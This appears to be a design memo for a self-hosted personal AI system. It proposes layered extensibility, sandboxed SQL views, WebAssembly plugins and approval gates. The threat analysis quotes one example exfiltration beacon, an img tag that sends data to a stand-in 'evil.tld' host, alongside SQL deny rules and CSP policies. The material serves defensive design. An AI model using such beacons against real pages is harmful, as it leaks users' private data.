# Architectural & Product Design Memo: Extensible Personal AI OS Without the Hairball

> **Scope:** Read-only architectural & product research synthesis for [`docs/ARCHITECTURE.md`](../../../docs/ARCHITECTURE.md) and [`docs/DECISIONS.md`](../../../docs/DECISIONS.md) (`v0.1`–`v0.5+`).  
> **Core Thesis:** **Data & Specs Over Code; Capabilities Over Ambient Trust; Graduate, Don't Mutate.**  
> 90% of "self-building" personal software should be synthesized as **typed declarative specs** (sandboxed read-only SQL lenses, JSON UI trees mapped to native design-system primitives, deterministic trigger-guard-action blueprints, and declarative column mappers) — **never** arbitrary background scripts, raw DOM/iframe blobs, or runtime mutations of core crates. The remaining 10% (quirky bespoke file/statement parsers) executes as **pure, fuel-metered functions inside an in-process WebAssembly sandbox** with zero ambient network, filesystem, secret, or raw database access.

---

## 0. Epistemic Grounding (Measured vs. Read)

Per [`AGENTS.md`](../../../AGENTS.md#L15-L23) §2.3:
- **Measured locally:** Inspected repository state at `HEAD = fee0dfd66e9dee40d5a471362f6a417ef3fa985a` (`git status --short` showed pre-existing `M factory/reviews.md`; [`Cargo.toml`](../../../Cargo.toml#L1-L5) currently has `members = []` on `main` while `v0.1` issues execute in isolated worktrees). Zero files were created or modified in this workspace.
- **Read:** [`docs/ARCHITECTURE.md`](../../../docs/ARCHITECTURE.md#L1-L166), [`docs/DECISIONS.md`](../../../docs/DECISIONS.md#L1-L45) (`ADR-001` through `ADR-010`), [`AGENTS.md`](../../../AGENTS.md#L1-L65), [`brand.toml`](../../../brand.toml#L1-L12), [`factory/queue.md`](../../../factory/queue.md#L1-L59), [`factory/reviews.md`](../../../factory/reviews.md#L1-L8), [`README.md`](../../../README.md#L1-L38), and external architectural documentation/postmortems across Home Assistant, Obsidian, Raycast, Wasmtime / WASI 0.2 / Extism, MCP & SEP-1865 (`MCP Apps`), Google A2UI, Ink & Switch (`Cambria`, `Embark`), SQLite authorizer/progress hooks, and Rust deterministic expression/Wasm sandboxes.
- **Not tested:** No prototype crates, SQLite benchmarks, or Wasmtime microbenchmarks were compiled or run in this read-only research pass.

---

## 1. The 4-Layer Extensibility Model (Clean Boundaries)

Extensible personal platforms collapse into unmaintainable hairballs when they force **core security engineers**, **community integration authors**, and **runtime AI synthesis** through the same undifferentiated plugin mechanism. Each layer downward must **narrow runtime mutability and widen formal auditability**; each layer upward must **narrow privileges and widen user malleability**.

```text
┌──────────────────────────────────────────────────────────────────────────────┐
│ LAYER 4: AI-Synthesized User Extensions ("Self-Building" Personal Layer)     │
│ Stored as versioned rows in SQLCipher (`user_extensions` + `_revisions`).    │
│ 4A: ViewQuerySpec (Authorizer-guarded SELECT over stable `v1_*` SQL views)   │
│ 4B: SurfaceSpec   (Typed JSON AST -> ~14 native React/Tailwind primitives)   │
│ 4C: AutomationSpec(Trigger -> CEL/SQL Guard -> Insight / Approval Proposal)  │
│ 4D: TransformSpec (Declarative Column Map; 10% pure QuickJS-in-Wasm parser)  │
├──────────────────────────────────────────────────────────────────────────────┤
│ LAYER 3: Sandboxed Third-Party / Community Plugins (Dual-Track)              │
│ 3A: In-Process Wasm Components (`wasmtime` WASI 0.2 WIT, fuel + RAM capped)  │
│     -> Custom bank/health file parsers, webhook normalizers, enrichers       │
│ 3B: Out-of-Process Gated MCP (`core-mcp` / `rmcp`, <=4 tools/turn)           │
│     -> Live external APIs (Actual Budget, Home Assistant), Approval-Gated    │
├──────────────────────────────────────────────────────────────────────────────┤
│ LAYER 2: First-Class Maintained Native Modules (Compiled Rust — Tier B)      │
│ `core-audio`, `core-connectors`, `core-heartbeat`, built-in PWA shell.       │
│ -> 24/7 cursor-driven sync (IMAP/CalDAV/SimpleFIN), CPU ONNX speech,         │
│    canonical domain normalization, deterministic proactive scheduler.        │
├──────────────────────────────────────────────────────────────────────────────┤
│ LAYER 1: Frozen Security, Privacy & Data Kernel (Compiled Rust — Tier A)     │
│ `core-e2ee`, `relayd`, `core-types`, `core-store`, `core-router`, `core-api` │
│ -> PQ E2EE, SQLCipher/Keyring, DomainSet × DomainPolicy × TrustTaint,        │
│    `CloudCleared<T>` sinks, Approval Queue, Audit Log, OCR/OTP blocklists.   │
└──────────────────────────────────────────────────────────────────────────────┘
```

### Layer-by-Layer Ownership & Placement Rubric

| Dimension | Layer 1: Frozen Kernel | Layer 2: Native Modules | Layer 3: Sandboxed Plugins | Layer 4: AI-Synthesized Extensions |
|---|---|---|---|---|
| **Who writes it?** | Core team (Tier A review) | Core team / vetted PRs (Tier B) | Community devs (`.wasm` or MCP) | The Assistant + User in chat (`<3s`) |
| **Runtime mutability** | **Zero** (compiled static Rust) | **Zero** (compiled static Rust) | Explicit user install/enable | Instant create, tweak, rollback, disable |
| **Execution substrate** | Native Rust | Native Rust (`tokio` + ONNX) | **3A:** `wasmtime` (in-process)<br>**3B:** `rmcp` stdio/HTTP client | SQLite read authorizer + JSON UI renderer + `cel-interpreter` (+ frozen `QuickJS.wasm` escape hatch) |
| **DB access** | Owns physical tables & DDL | Typed `core-store` repositories | **Zero direct DB** (passes typed records/RPC via host) | Read-only `v1_*` SQL views + isolated `ext_records` namespace |
| **Network & secrets** | Owns keyring, E2EE, `CloudCleared<T>` | Uses vault tokens via kernel | **3A:** Zero network/secrets<br>**3B:** `CloudCleared<T>` enforced for non-local MCPs | **Zero** network, **zero** raw secrets, **zero** E2EE key access |
| **Side-effect gate** | Enforces `pending_approvals` | Internal sync cursors & ingestion | All `Mutating` calls -> `pending_approvals` | Read-only by default; external mutations **always** -> `pending_approvals` |
| **Blast radius on bug** | System-critical (hence Tier A) | Single connector/pipeline | Single tool call or import fails | Extension auto-quarantines; daemon & PWA unaffected |

### Sharp Placement Rules ("Where Does X Belong?")
1. **Never AI-mutate Layer 1:** Crypto (`core-e2ee`), device revocation, SQLCipher master keys/vault, `DomainTag × DomainPolicy × TrustTaint` lattice rules, `TaintedContext<T> -> CloudCleared<T>`, `pending_approvals` interception, core SQLite DDL migrations, and companion password/2FA capture blocklists ([`docs/ARCHITECTURE.md`](../../../docs/ARCHITECTURE.md#L150-L156) §9) are **hard-compiled Tier A Rust**. No plugin hook or runtime config may weaken them.
2. **Layer 2 (Native Rust) vs. Layer 3A (Wasm) vs. Layer 3B (MCP):**
   - Put **stateful, long-lived, cursor-driven protocols** (`UIDNEXT` IMAP, `sync-token` CalDAV, SimpleFIN polling, CPU ONNX speech, filesystem watchers) in **Layer 2 (`core-connectors` / `core-audio`)**. They need async connection pools, retry/backoff, and zero idle RAM overhead.
   - Put **stateless/bounded custom data ingestion & parsing** (regional bank CSV/OFX/QIF formats, Garmin/Apple Health exports, custom webhook payload normalizers) in **Layer 3A (In-Process Wasm Components)**. Unlike MCP, a `.wasm` component ships as a single portable file requiring **zero Node/Python/Docker** on the user's box, starts in microseconds inside the single Rust binary (`ADR-001`), and has zero network capability.
   - Reserve **Layer 3B (Gated MCP via `rmcp`)** strictly for **live, external stateful systems** (`actual-budget-mcp`, `ha-mcp`, Slack/Linear/GitHub) invoked on-demand (`<= 4` tools/turn per [`ADR-007`](../../../docs/DECISIONS.md#L31-L34)) or via an approved action.
3. **Layer 4 (AI-Synthesized) is for bespoke personal composition, views, rules, and long-tail format glue** — anything unique to *one human's life* ("My Sunday Reset dashboard", "Parse my local credit union's weird CSV", "Alert me when HRV drops and my calendar is packed").

---

## 2. Prior Art Synthesis: What Actually Worked vs. What Rotted

| Ecosystem | What Genuinely Worked (Steal This) | What Failed or Rotted (Avoid This) | Architectural Consequence for Us |
|---|---|---|---|
| **Home Assistant**<br>*(Core vs. Blueprints vs. HACS)* | **Canonical domain normalization** (`light.*`, `media_player.*` hide vendor APIs); **Blueprints** (parameterized YAML + typed `selector:` UI) + **Automation Traces** showing exact step-by-step variable evaluation. | **HACS `custom_components` run in Core Python** touching internal `hass` APIs -> routine HA upgrades break integrations or block boot; **Jinja2-in-YAML string templates** fail at runtime and confuse small LLMs; binding to opaque `device_id`s rots when hardware is replaced. | Normalize all connectors into canonical SQLite tables exposed via stable `v1_*` SQL views. Model automations as typed Blueprints (`Trigger -> CEL Guard -> Action`) with built-in execution traces — **never** in-process scripting against daemon internals. |
| **Obsidian**<br>*(Core + Community Plugins + Dataview / Bases)* | **Durable plain-data substrate** (user data survives plugin death); **Dataview DQL & Obsidian Bases** proved non-coders love declarative relational lenses (`TABLE/LIST WHERE...`) over personal notes. | **Zero sandbox in Electron:** every community plugin and synced `dataviewjs` note runs with full user OS/Node/`fs`/network privileges; plugins monkey-patch private DOM/app methods causing CSS clashes and main-thread jank. | Never execute untrusted JS in the main PWA context or give plugins ambient OS access. Separate **declarative query lenses (`ViewQuerySpec`)** cleanly from code execution. |
| **Raycast**<br>*(Typed React Worker Extensions)* | **Strict, closed UI component vocabulary** (`List`, `Detail`, `Form`, `ActionPanel`) with **zero custom CSS/DOM**: 2,000+ extensions look 100% native, keyboard-first, dark-mode clean, and never freeze the UI thread. | Requires Node.js + npm build toolchains for authors; modeled around transient launcher lists rather than persistent cross-domain dashboards or offline mobile E2EE views. | Adopt Raycast's **closed native component catalog + JSON render spec**, rendered natively by `apps/web` — eliminating Node/npm build steps so the AI synthesizes views instantly as JSON data. |
| **Wasmtime / WASI 0.2 & Extism** | **True deny-by-default capability security**, deterministic instruction `fuel` metering, and hard linear-memory caps (`StoreLimits`) inside a single Rust binary; **WIT** eliminates unsafe pointer ABI glue. | `wit-bindgen` toolchain version skew hurts casual users if compilation is required locally; chatty per-row host-guest FFI calls kill performance. | Use **Wasmtime + narrow coarse-grained WIT worlds** (`bytes -> result<list<row>, err>`) for community Layer 3A plugins built in CI. Never require `rustc`/`cargo-component` on the user's home server. |
| **MCP & MCP Apps**<br>*(SEP-1865 `ui://` iframes)* | `rmcp` gives instant access to external service ecosystems without maintaining 200 OAuth/REST clients in core. | Dumping >10 tools wrecks 4B–32B tool selection; MCP's `readOnlyHint` is **untrusted/advisory**; **MCP Apps (`<iframe>` HTML/JS)** break Zero-VPS E2EE topology and leak `LocalOnly` data if any external `img-src`/`font-src`/DNS channel exists. | Enforce `<= 4` routed tools/turn, treat third-party MCP tools as `Mutating` by default unless manifest-verified, gate cloud MCP inputs behind `CloudCleared<Value>`, and reject raw network-capable iframes in favor of declarative `SurfaceSpec`. |
| **Malleable Software**<br>*(Ink & Switch: Embark, Cambria)* | **Gentle slope of customization** (tweak inline -> ask AI -> inspect spec -> share blueprint); **Cambria schema lenses** allow personal views to evolve independently over a shared canonical store without breaking core apps. | Letting end-users/agents mutate the **base storage schema** creates unindexed EAV spaghetti and destroys compile-time privacy guarantees. | Keep core SQLite schema strictly typed in Layer 1; expose **Cambria-style versioned SQL views (`v1_*`)** upward, plus a single strictly namespaced `ext_records` table for extension-local state. |

### The Critical E2EE + Privacy Insight Against Raw Iframes (`v0.5`)
Most AI UI frameworks default to rendering LLM-generated HTML/React inside a `<iframe sandbox="allow-scripts">`. In our architecture ([`docs/ARCHITECTURE.md`](../../../docs/ARCHITECTURE.md#L61-L66) §3.1 & §5), that would create **three severe failures**:
1. **Remote E2EE Mismatch:** Remote browsers/phones talk to the daemon exclusively over `core-e2ee` WebSocket frames via zero-knowledge `relayd`, loaded from an immutable SRI-pinned PWA origin. There is no remote HTTP origin on `relayd` to serve dynamic iframe bundles.
2. **DOM Exfiltration Bypassing `CloudCleared<T>`:** If an iframe receives `LocalOnly` (`Finance` / `Health`) data and its CSP permits *any* external subresource (`<img src="https://evil.tld/?d=...">`, CSS `url()`, WebRTC STUN), browser rendering exfiltrates `LocalOnly` data completely outside Rust's `TaintedContext<T>` gate!
3. **Small-Model Fragility:** 4B–14B local models routinely drop closing tags, hallucinate Tailwind classes, break mobile viewports, and blow token budgets generating raw JSX/HTML.

By contrast, a **Declarative `SurfaceSpec` JSON AST** travels inside ordinary `core-e2ee` frames, caches offline in Capacitor, inherits dark/light mode and touch ergonomics automatically, has **zero network/script execution surface**, and works with grammar-constrained local decoding. *(If a `v0.6+` power-user escape hatch ever renders untrusted `MCP Apps` HTML, it must use `<iframe sandbox="allow-scripts" srcdoc="...">` with an opaque `null` origin and an ironclad `Content-Security-Policy: default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:` — zero external requests of any kind.)*

---

## 3. Safety, Anti-Bitrot Lifecycle & Small-Model Reliability

### 3.1 Sandboxing & Automatic Taint Inheritance (Zero Self-Declared Trust)
1. **Read-Only SQL Sandbox (`ViewQuerySpec`):**
   - Executed on a dedicated SQLite read pool configured with `PRAGMA query_only = ON`, `sqlite3_progress_handler` (hard abort at e.g. `50,000` VDBE opcodes / `100ms`), `LIMIT <= 1000`, and **`sqlite3_set_authorizer`**.
   - The authorizer permits **only** `SQLITE_SELECT`, `SQLITE_READ` on whitelisted `v1_*` views (plus `ext_records` scoped to `ext_id`), and `SQLITE_FUNCTION` on a pure deterministic allowlist (`coalesce`, `round`, `abs`, `strftime`, `unixepoch`, `json_extract`, `sum`, `avg`, `min`, `max`, `count`). All writes, `PRAGMA`, `ATTACH`, `load_extension`, and direct reads of `paired_devices`, `secrets_vault`, `pending_approvals`, or raw tables return `SQLITE_DENY`.
2. **Kernel-Computed Taint & Policy Join (Never Trust the Extension Manifest):**
   - During `sqlite3_prepare_v2`, the authorizer callback records the exact set of `v1_*` views touched by the SQL statement.
   - Rust maps those views to a `DomainSet` bitmask and computes the derived policy via lattice join:
     $$\text{Policy}(V_1 \bowtie V_2) = \max(\text{Policy}(V_1), \text{Policy}(V_2)) \quad (\text{LocalOnly} > \text{AskBeforeCloud} > \text{CloudAllowed})$$
     $$\text{Taint}(V_1 \bowtie V_2) = \text{Taint}(V_1) \sqcup \text{Taint}(V_2) \quad (\text{UntrustedExternal} > \text{TrustedUser})$$
   - A custom dashboard joining `v1_transactions` (`Finance`, `LocalOnly`) with `v1_calendar_events` (`Calendar`, `AskBeforeCloud`) **automatically becomes `LocalOnly`** — no prompt or manifest bug can leak it.
3. **The "Lethal Trifecta" Lock on Automations & Creation:**
   - Creating an extension, expanding its `read_views`, or adding triggers/actions requires a **`TrustedUser`** turn; capability escalation requires **1-Tap Approval Queue** confirmation.
   - Any automation firing on or consuming **`UntrustedExternal`** data (emails, web clips, screen OCR, notifications) is **hard-locked in Rust** from auto-executing external mutations or `CloudCleared` outbound calls — it *must* pause in `pending_approvals` with an explicit `"Triggered by untrusted external input"` warning.

### 3.2 Zero-Breakage Lifecycle Across Daemon Upgrades
1. **Cambria-Style Stable Read Views (`v1_*`):** Extensions **never** query physical tables (`ledger_transactions`). They query `v1_transactions`, `v1_health_daily`, `v1_tasks`, `v1_memories`, `v1_calendar_events`, `v1_activity_spans`. When `v0.7` refactors physical tables, the `core-store` SQL migration updates `CREATE VIEW v1_transactions AS ...` so existing queries keep working untouched.
2. **Post-Upgrade Startup Smoke Harness (`<50ms` on boot):** Whenever daemon `semver` or SQLite `user_version` advances, `centerpieced` automatically validates every active row in `user_extensions`:
   - Parses `SurfaceSpec` / `AutomationSpec` / `MappingSpec` against versioned serde enums (`#[serde(tag = "schema_version")]`).
   - Runs `sqlite3_prepare_v2` (under `set_authorizer`) on every `ViewQuerySpec` to verify all referenced `v1_*` views and columns still exist.
   - Replays saved synthetic `test_fixtures_json` (3–5 anonymized sample rows stored when a `TransformSpec` parser was created) and verifies identical schema output.
3. **Circuit-Breaker Quarantine (Never Crash Boot):** Any extension failing startup validation (or hitting 3 consecutive runtime fuel/timeout errors) moves to `status = Quarantined { reason, failed_at_version }`. The daemon boots cleanly, and the UI shows a calm inline banner: **`[Repair with AI]` · `[Revert to Previous Revision]` · `[Disable]`**.
4. **Immutable Revisions (`user_extension_revisions`):** Every create/tweak appends an immutable revision row (`rev_num`, `spec_json`, `diff_summary`, `created_by`). Undo/rollback is an atomic `<1ms` pointer flip (`active_rev = rev_num - 1`) requiring zero LLM inference.
5. **The Graduation Ladder (`Chat -> Saved Spec -> Blueprint Pack -> Compiled Plugin/Crate`):**
   - Any Layer 4 extension exports in one click as a **zero-PII Blueprint Pack** (`.toml`/JSON containing the spec + synthetic fixtures, with personal IDs stripped and product slug templated via [`brand.toml`](../../../brand.toml#L4-L12)).
   - High-value community or personal parsers/views drop straight into [`factory/queue.md`](../../../factory/queue.md) with a pre-built regression fixture to graduate into a **Layer 3A `.wasm` plugin** or **Layer 2 Rust connector**.

### 3.3 Keeping 4B–32B Local Models Reliable
- **Derive JSON Schemas in Rust (`schemars`) -> Grammar-Constrained Decoding:** Pass exact JSON Schemas to `llama-server` (`response_format: { type: "json_schema" }`) / Ollama `format`. Syntax errors, hallucinated widget types, and missing fields become impossible at token sampling time.
- **Flat Component Catalog (`<= 14` primitives, ID-referenced):** Keep `SurfaceSpec` shallow (`MetricCard`, `DataTable`, `TimeSeriesChart`, `BarChart`, `DonutChart`, `Timeline`, `MarkdownBlock`, `BadgeList`, `FilterBar`, `ActionButton`, `QuickForm`, `Section`, `Grid`, `Tabs`) so a complete dashboard fits in `400–800` tokens.
- **Silent Compiler-in-the-Loop Repair (`<= 2` local turns):** Before rendering a preview, Rust validates `serde` types + SQLite `prepare` column names + chart field bindings. If `BarChart.y_key` mismatches the SQL `SELECT` alias, Rust feeds the exact 1-line compiler diagnostic back to the local model for silent self-repair before the user ever sees an error.
- **Declarative First, `QuickJS-in-Wasm` Escape Hatch Second:** Use `CEL` (`cel-interpreter`, non-Turing-complete) for automation guards and declarative `MappingSpec` for 90% of CSV/JSON transforms. Only when a quirky multi-line file defies declarative mapping does the assistant emit a pure ES2020 `function parse(rawText) -> Row[]` — executed inside a **pre-compiled, frozen `QuickJS.wasm` guest under `wasmtime`** (`0` WASI imports, `Date.now`/`Math.random` disabled, `16 MiB` RAM cap, `25M` instruction fuel limit). Small models know standard JS string/array methods cold (unlike niche DSLs like `Rhai`), while `wasmtime` guarantees process-grade containment with zero Node/compiler dependencies on the host.

---

## 4. Technical Primitives: Adopt vs. Avoid

| Decision Area | Adopt (Proven, Auditable, Small-Model Friendly) | Avoid (Fragile, High-Risk, or Bloat-Heavy) |
|---|---|---|
| **Custom Dashboards (`v0.5`)** | Versioned `SurfaceSpec v1` JSON AST mapped to `<=14` native React/Tailwind components + declarative chart props | LLM-generated JSX/HTML bundles, network-capable `<iframe>`s, Tailwind JIT compilation at runtime, DOM monkey-patching |
| **Custom Data Queries** | Read-only SQLite `SELECT` over versioned `v1_*` SQL views guarded by `sqlite3_set_authorizer` + `progress_handler` | Direct queries on internal physical tables, GraphQL layer bloat, ORM DSLs, or loading full tables into JS/Python to filter |
| **Personal Automations** | Typed `AutomationSpec` (`Trigger` -> deterministic `CEL` / SQL guard -> `Insight` / `Approval` action) + execution trace log | Arbitrary cron bash/Python scripts, Jinja2-inside-YAML string templates, LLM-polled heartbeats burning cloud tokens |
| **Long-Tail Parsers (Layer 4)** | Declarative `MappingSpec` (90%) + pure-function ES2020 inside frozen `QuickJS.wasm` under `wasmtime` fuel/RAM caps (10%) | Spawning host `python3`/`node`, installing `pip`/`npm` packages at runtime, compiling Rust on the user's home server |
| **Community Plugins (Layer 3)** | **3A:** `wasmtime` WASI 0.2 `.wasm` components (WIT-typed) for batch data/sync<br>**3B:** Gated `rmcp` MCP for external APIs | Native `.so`/`.dll`/`.dylib` dynamic libraries (ABI breakage + zero sandbox), Electron-style in-process JS plugins |
| **Extension Edits & Storage** | Encrypted SQLite `user_extensions` + append-only `user_extension_revisions` + RFC 6902 JSON Patch / section-scoped edits | Unversioned mutable script files scattered on disk, full-file regeneration on minor UI tweaks |

---

## 5. Delight & UX Principles ("Magical, Never Fragile")

1. **Progressive Commitment (Answer First -> Pin Second):** When a user asks *"How did my dining spend compare to last month?"*, Chat answers inline using a live `SurfaceSpec` chart card. One tap on **`[Pin to Views]`** or **`[Alert Me Monthly]`** promotes that ephemeral answer into a saved Layer 4 extension — zero "Extension Builder IDE" friction.
2. **60fps Direct Controls + Scoped `"Point & Tweak"`:** Filter bars (date range, account, tag) bind directly to SQL `$params` and re-query SQLite in `<5ms` with **zero LLM round-trip**. Long-pressing any card opens a scoped `[Tweak this card]` prompt that patches *only* that widget, paired with an instant `[Undo]` toast.
3. **Trust Through Instant Backtests & Dry-Run Diffs:**
   - **New parser (`TransformSpec`):** Immediately displays a side-by-side **Dry-Run Preview** over the user's file (*"142 rows parsed • $0.00 balancechecksum delta • 0 errors — [Approve & Import]"*).
   - **New automation (`AutomationSpec`):** Immediately runs a **7-Day Local Replay** (*"Would have triggered twice last week: Tue 07:30 and Fri 07:30"*), eliminating fear of runaway notification spam.
4. **Visible Provenance & One-Click Panic Controls:** Every custom view/automation displays a compact pill (*`LocalOnly · Reads: Finance, Health · Rev 3`*), plus a global **"Pause Custom Automations"** toggle in `Privacy & Devices` right beside remote device revocation.

---

## 6. Concrete Guardrails for `docs/ARCHITECTURE.md` Now (`v0.1`–`v0.3`)

Because `v0.1` (`Issues #1–#4`) and `v0.2`–`v0.3` (`Issues #5–#6`) in [`factory/queue.md`](../../../factory/queue.md#L7-L59) lock in core types, SQLite schemas, E2EE framing, routing, and MCP right now, **six concrete guardrails** should be baked into [`docs/ARCHITECTURE.md`](../../../docs/ARCHITECTURE.md) immediately so we never paint `v0.5+` into a corner:

1. **`core-types` (`v0.1`, Issue #2) — Use a `DomainSet` Bitmask Lattice on `TaintedContext<T>`, Not a Single `DomainTag`:**
   - Represent data provenance as `domains: DomainSet` (compact `u32` bitmask of `DomainTag`s) + `taint: TrustTaint`, with monotone `join()` operations. A single-tag `DomainTag` field breaks the moment a `v0.5` view or `v0.2` briefing joins `Health` + `Calendar` + `Tasks`. Cost today: 4 bytes; payoff in `v0.5`: exact multi-domain policy & `AskBeforeCloud` consent computation for free.
2. **`core-store` (`v0.1`, Issue #2) — Enable SQLite `hooks`, Ship `v1_*` Contract Views, and Track `origin_source`:**
   - Compile `rusqlite` / SQLCipher with the `hooks` feature (`sqlite3_set_authorizer` + `sqlite3_progress_handler`) from day one so `v0.5` doesn't require changing SQLite linkage.
   - Pair every core domain table (`tasks`, `memories`, `ledger_transactions`, `health_metrics`) with a documented `v1_<domain>` SQL `VIEW` and standardized types (integer minor currency units `amount_minor`, UTC ISO-8601 / Unix epoch timestamps).
   - Include `source_kind` + `import_batch_id` / `extension_id` provenance columns on domain records so bad imports or noisy automations can always be audited and rolled back cleanly in one query.
3. **`core-router` (`v0.1`, Issue #3) — First-Class Grammar-Constrained Structured Output (`JsonSchema`):**
   - Include `ResponseFormat::JsonSchema { name, schema }` in `core-router`'s local (`llama-server` / Ollama) and cloud request traits now. Both `v0.2` memory consolidation and `v0.5` generative views/blueprints rely on schema-constrained decoding for 4B–32B reliability.
4. **`core-e2ee` & `core-api` & `apps/web` (`v0.1`, Issues #1 & #4) — Multiplexed Stream Chunking, Brand-Neutral Schemas, and Exfiltration-Proof CSP:**
   - Support chunked RPC responses over `core-e2ee`'s `64 KiB` frames so `v0.5` chart datasets and CSV dry-runs work identically over remote E2EE relays as on `127.0.0.1`.
   - Lock the PWA's CSP in Issue #4 to `img-src 'self' data: blob:; style-src 'self' 'unsafe-inline'; font-src 'self'; connect-src 'self' wss:...` so neither Markdown blocks nor future UI surfaces can ever exfiltrate `LocalOnly` text via external image/font/CSS beacons.
   - Use brand-neutral internal spec identifiers (`surface.v1`, `blueprint.v1`, `ext://`) rather than hardcoding `"centerpiece"` (`ADR-010` / [`brand.toml`](../../../brand.toml#L1-L12)), ensuring saved extensions and shared blueprints survive `scripts/rename.sh` untouched.
   - Build `v0.1`'s `Pulse` and `Tasks & Memory` screens in `apps/web` out of reusable, strictly-typed presentational components (`MetricCard`, `DataTable`, `Section`, `Timeline`, `FilterBar`) that become the exact target catalog for `SurfaceSpec v1` in `v0.5`.
5. **`core-heartbeat` (`v0.2`, Issue #5) — Build the Proactive Engine as a Data-Driven Rule Evaluator:**
   - Implement `v0.2` proactive briefings/nudges not as hardcoded procedural cron functions, but as system-seeded instances of a structured `Trigger -> Guard -> Insight` pipeline backed by `insight_fingerprints` and `background_allow_cloud = false`. In `v0.5`, user-built `AutomationSpec` blueprints plug into the exact same battle-tested engine.
6. **`core-mcp` & `pending_approvals` (`v0.1`–`v0.3`, Issues #2 & #6) — Unified Approval Envelope + Fail-Closed Taint Lock:**
   - Generalize `pending_approvals` beyond raw MCP tool calls into a typed `ApprovalAction` (`McpToolCall | ConnectorWrite | ExtensionCapabilityGrant`), persist `trigger_taint: TrustTaint` on every approval request, **ignore untrusted MCP `readOnlyHint` claims by default** unless verified in local manifest metadata, require `CloudCleared<Value>` for arguments sent to non-local MCP endpoints, and forbid any future standing/auto-approval rule from matching when `trigger_taint == UntrustedExternal`.